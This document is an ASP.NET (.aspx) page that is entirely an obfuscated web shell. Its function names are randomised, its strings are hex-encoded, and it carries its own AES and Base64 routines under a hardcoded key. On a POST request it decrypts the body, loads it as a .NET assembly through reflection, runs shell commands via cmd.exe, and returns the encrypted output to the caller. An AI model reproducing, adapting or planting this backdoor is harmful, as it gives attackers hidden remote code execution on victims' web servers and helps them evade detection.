<%@ Page Language="C#" %><script runat="server">
    static string k = new string(new char[]{(char)0x61,(char)0x30,(char)0x36,(char)0x62,(char)0x33,(char)0x66,(char)0x34,(char)0x32,(char)0x32,(char)0x39,(char)0x34,(char)0x31,(char)0x34,(char)0x32,(char)0x38,(char)0x64});
    static int i3k4dy(int a, int b) { int p = 0; for (int i = 0; i < 8; i++) { if ((b & 1) != 0) { p ^= a; } int hi = a & 0x80; a = (a << 1) & 0xFF; if (hi != 0) { a ^= 0x1b; } b = (b >> 1); } return p; }
    static int s9h4773b(int v, int n) { return ((v << n) | (v >> (8 - n))) & 0xFF; }
    static int[] jwone4(bool inv)
    {
        int[] ex = new int[256]; int[] lg = new int[256]; int x = 1;
        for (int i = 0; i < 255; i++) { ex[i] = x; lg[x] = i; x = i3k4dy(x, 3); }
        int[] sb = new int[256]; int[] isb = new int[256];
        for (int i = 0; i < 256; i++)
        {
            int s = (i == 0) ? 0 : ex[(255 - lg[i]) % 255];
            int v = s ^ s9h4773b(s, 1) ^ s9h4773b(s, 2) ^ s9h4773b(s, 3) ^ s9h4773b(s, 4) ^ 0x63;
            sb[i] = v; isb[v] = i;
        }
        return inv ? isb : sb;
    }
    static int[][] kbpa50dj(byte[] key)
    {
        int[] sb = jwone4(false);
        int[] rc = { 0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36 };
        int[][] w = new int[44][];
        for (int i = 0; i < 4; i++) { w[i] = new int[] { key[4 * i] & 0xFF, key[4 * i + 1] & 0xFF, key[4 * i + 2] & 0xFF, key[4 * i + 3] & 0xFF }; }
        for (int i = 4; i < 44; i++)
        {
            int[] t = new int[] { w[i - 1][0], w[i - 1][1], w[i - 1][2], w[i - 1][3] };
            if (i % 4 == 0) { t = new int[] { t[1], t[2], t[3], t[0] }; for (int j = 0; j < 4; j++) { t[j] = sb[t[j]]; } t[0] ^= rc[i / 4]; }
            w[i] = new int[] { w[i - 4][0] ^ t[0], w[i - 4][1] ^ t[1], w[i - 4][2] ^ t[2], w[i - 4][3] ^ t[3] };
        }
        return w;
    }
    static void kxnxbf6o(int[][] st, int[][] w, int rd) { for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] ^= w[4 * rd + c][r]; } } }
    static void uf5kr(int[][] st) { for (int r = 1; r < 4; r++) { int[] t = new int[4]; for (int c = 0; c < 4; c++) { t[(c + r) % 4] = st[r][c]; } st[r] = t; } }
    static void lwm2w(int[][] st, int[] isb) { for (int r = 0; r < 4; r++) { for (int c = 0; c < 4; c++) { st[r][c] = isb[st[r][c]]; } } }
    static void bl70vj(int[][] st) { for (int c = 0; c < 4; c++) { int a0 = st[0][c], a1 = st[1][c], a2 = st[2][c], a3 = st[3][c]; st[0][c] = i3k4dy(a0, 14) ^ i3k4dy(a1, 11) ^ i3k4dy(a2, 13) ^ i3k4dy(a3, 9); st[1][c] = i3k4dy(a0, 9) ^ i3k4dy(a1, 14) ^ i3k4dy(a2, 11) ^ i3k4dy(a3, 13); st[2][c] = i3k4dy(a0, 13) ^ i3k4dy(a1, 9) ^ i3k4dy(a2, 14) ^ i3k4dy(a3, 11); st[3][c] = i3k4dy(a0, 11) ^ i3k4dy(a1, 13) ^ i3k4dy(a2, 9) ^ i3k4dy(a3, 14); } }
    static byte[] r8gjusm4(byte[] in16, int[][] w, int[] isb) { int[][] st = new int[4][]; for (int r = 0; r < 4; r++) st[r] = new int[4]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] = in16[r + 4 * c] & 0xFF; } } kxnxbf6o(st, w, 10); for (int rd = 9; rd >= 1; rd--) { uf5kr(st); lwm2w(st, isb); kxnxbf6o(st, w, rd); bl70vj(st); } uf5kr(st); lwm2w(st, isb); kxnxbf6o(st, w, 0); byte[] o = new byte[16]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { o[r + 4 * c] = (byte)st[r][c]; } } return o; }
    static void ompg5fn0(int[][] st) { for (int r = 1; r < 4; r++) { int[] t = new int[4]; for (int c = 0; c < 4; c++) { t[c] = st[r][(c + r) % 4]; } st[r] = t; } }
    static void uhzagudit(int[][] st) { int[] sb = jwone4(false); for (int r = 0; r < 4; r++) { for (int c = 0; c < 4; c++) { st[r][c] = sb[st[r][c]]; } } }
    static void nlx1pzst2(int[][] st) { for (int c = 0; c < 4; c++) { int a0 = st[0][c], a1 = st[1][c], a2 = st[2][c], a3 = st[3][c]; st[0][c] = i3k4dy(a0, 2) ^ i3k4dy(a1, 3) ^ a2 ^ a3; st[1][c] = a0 ^ i3k4dy(a1, 2) ^ i3k4dy(a2, 3) ^ a3; st[2][c] = a0 ^ a1 ^ i3k4dy(a2, 2) ^ i3k4dy(a3, 3); st[3][c] = i3k4dy(a0, 3) ^ a1 ^ a2 ^ i3k4dy(a3, 2); } }
    static byte[] ai7t2(byte[] in16, int[][] w) { int[][] st = new int[4][]; for (int r = 0; r < 4; r++) st[r] = new int[4]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] = in16[r + 4 * c] & 0xFF; } } kxnxbf6o(st, w, 0); for (int rd = 1; rd <= 9; rd++) { uhzagudit(st); ompg5fn0(st); nlx1pzst2(st); kxnxbf6o(st, w, rd); } uhzagudit(st); ompg5fn0(st); kxnxbf6o(st, w, 10); byte[] o = new byte[16]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { o[r + 4 * c] = (byte)st[r][c]; } } return o; }
    static byte[] xvyzu(byte[] data, byte[] key)
    {
        int[][] w = kbpa50dj(key); int[] isb = jwone4(true);
        byte[] o = new byte[data.Length];
        for (int p = 0; p < data.Length; p += 16)
        {
            byte[] blk = new byte[16];
            for (int j = 0; j < 16; j++) blk[j] = data[p + j];
            byte[] dc = r8gjusm4(blk, w, isb);
            for (int j = 0; j < 16; j++) o[p + j] = dc[j];
        }
        int pad = o[o.Length - 1] & 0xFF;
        if (pad >= 1 && pad <= 16) { byte[] o2 = new byte[o.Length - pad]; for (int j = 0; j < o2.Length; j++) o2[j] = o[j]; return o2; }
        return o;
    }
    static byte[] josm4c6(byte[] data, byte[] key)
    {
        int pad = 16 - (data.Length % 16);
        byte[] p = new byte[data.Length + pad];
        for (int i = 0; i < data.Length; i++) p[i] = data[i];
        for (int i = 0; i < pad; i++) p[data.Length + i] = (byte)pad;
        int[][] w = kbpa50dj(key);
        byte[] o = new byte[p.Length];
        for (int b = 0; b < p.Length; b += 16)
        {
            byte[] blk = new byte[16];
            for (int j = 0; j < 16; j++) blk[j] = p[b + j];
            byte[] en = ai7t2(blk, w);
            for (int j = 0; j < 16; j++) o[b + j] = en[j];
        }
        return o;
    }
    static byte[] ga0ni6a23(string s)
    {
        string t = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        int n = s.Length;
        while (n > 0 && s[n - 1] == '=') n--;
        byte[] o = new byte[n * 6 / 8];
        int buf = 0, bits = 0, j = 0;
        for (int i = 0; i < n; i++)
        {
            int v = t.IndexOf(s[i]);
            if (v < 0) continue;
            buf = (buf << 6) | v; bits += 6;
            if (bits >= 8) { bits -= 8; o[j++] = (byte)((buf >> bits) & 0xFF); }
        }
        return o;
    }
    static string wf8pl6(byte[] d)
    {
        string t = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        System.Text.StringBuilder sb = new System.Text.StringBuilder();
        for (int i = 0; i < d.Length; i += 3)
        {
            int b0 = d[i], b1 = (i + 1 < d.Length) ? d[i + 1] : 0, b2 = (i + 2 < d.Length) ? d[i + 2] : 0;
            sb.Append(t[(b0 >> 2) & 0x3F]);
            sb.Append(t[((b0 & 3) << 4 | (b1 >> 4)) & 0x3F]);
            sb.Append(i + 1 < d.Length ? t[((b1 & 15) << 2 | (b2 >> 6)) & 0x3F] : '=');
            sb.Append(i + 2 < d.Length ? t[b2 & 0x3F] : '=');
        }
        return sb.ToString();
    }
    static string nuqfj7l8m(string h)
    {
        byte[] b = new byte[h.Length / 2];
        for (int i = 0; i < b.Length; i++) { b[i] = (byte)System.Convert.ToInt32(h.Substring(i * 2, 2), 16); }
        return System.Text.Encoding.ASCII.GetString(b);
    }
    private byte[] Decrypt(byte[] d)
    {
        return xvyzu(ga0ni6a23(System.Text.Encoding.ASCII.GetString(d).Trim()), System.Text.Encoding.UTF8.GetBytes(k));
    }
    private byte[] Encrypt(byte[] d)
    {
        return System.Text.Encoding.ASCII.GetBytes(wf8pl6(josm4c6(d, System.Text.Encoding.UTF8.GetBytes(k))));
    }

    static int oyxtk(int x){return (x ^ 495) & 0xFFFF;}
    static int ezyhk(int x){return (x ^ 314) & 0xFFFF;}
</script><% if ("POST".Equals(Request.HttpMethod)) { Response.Clear(); byte[] c = Request.BinaryRead(Request.ContentLength); try { byte[] m = Decrypt(c); System.Web.HttpContext.Current.Items["k1"] = m; Type t = Type.GetType(System.Text.Encoding.ASCII.GetString(new byte[] { 0x53, 0x79, 0x73, 0x74, 0x65, 0x6d, 0x2e, 0x52, 0x65, 0x66, 0x6c, 0x65, 0x63, 0x74, 0x69, 0x6f, 0x6e, 0x2e, 0x41, 0x73, 0x73, 0x65, 0x6d, 0x62, 0x6c, 0x79 })); object o = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x4c, 0x6f, 0x61, 0x64 }), new Type[] { typeof(byte[]) }).Invoke(null, new object[] { m }); object p = t.GetMethod(System.Text.Encoding.ASCII.GetString(new byte[] { 0x43, 0x72, 0x65, 0x61, 0x74, 0x65, 0x49, 0x6e, 0x73, 0x74, 0x61, 0x6e, 0x63, 0x65 }), new Type[] { typeof(string) }).Invoke(o, new object[] { System.Text.Encoding.ASCII.GetString(new byte[] { 0x55 }) }); p.Equals(this);                 if (System.Web.HttpContext.Current.Items["cmd"] != null) {     string oc = "";     string st2 = "success";     try     {         Type pi = Type.GetType(nuqfj7l8m("53797374656d2e446961676e6f73746963732e50726f636573735374617274496e666f2c2053797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d62373761356335363139333465303839"));         object ps = System.Activator.CreateInstance(pi, new object[] { nuqfj7l8m("636d642e657865"), "/c " + (string)System.Web.HttpContext.Current.Items["cmd"] });         pi.GetProperty(nuqfj7l8m("52656469726563745374616e646172644f7574707574")).SetValue(ps, true, null);         pi.GetProperty(nuqfj7l8m("52656469726563745374616e646172644572726f72")).SetValue(ps, true, null);         pi.GetProperty(nuqfj7l8m("5573655368656c6c45786563757465")).SetValue(ps, false, null);         pi.GetProperty(nuqfj7l8m("4372656174654e6f57696e646f77")).SetValue(ps, true, null);         Type pt = Type.GetType(nuqfj7l8m("53797374656d2e446961676e6f73746963732e50726f636573732c2053797374656d2c2056657273696f6e3d342e302e302e302c2043756c747572653d6e65757472616c2c205075626c69634b6579546f6b656e3d62373761356335363139333465303839"));         object pr = pt.GetMethod(nuqfj7l8m("5374617274"), new Type[] { pi }).Invoke(null, new object[] { ps });         object so2 = pt.GetProperty(nuqfj7l8m("5374616e646172644f7574707574")).GetValue(pr, null);         object se2 = pt.GetProperty(nuqfj7l8m("5374616e646172644572726f72")).GetValue(pr, null);         oc = (string)so2.GetType().GetMethod(nuqfj7l8m("52656164546f456e64")).Invoke(so2, null);         oc += (string)se2.GetType().GetMethod(nuqfj7l8m("52656164546f456e64")).Invoke(se2, null);         pt.GetMethod(nuqfj7l8m("57616974466f7245786974"), new Type[0]).Invoke(pr, null);     }     catch (Exception ex) { st2 = "fail"; oc = ex.ToString(); }     byte[] jb = System.Text.Encoding.UTF8.GetBytes("{\"status\":\"" + System.Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(st2)) + "\",\"msg\":\"" + System.Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(oc)) + "\"}");     byte[] er = Encrypt(jb);     System.Web.HttpContext.Current.Response.OutputStream.Write(er, 0, er.Length);     System.Web.HttpContext.Current.Response.OutputStream.Flush(); } } catch (Exception e) { } } %>
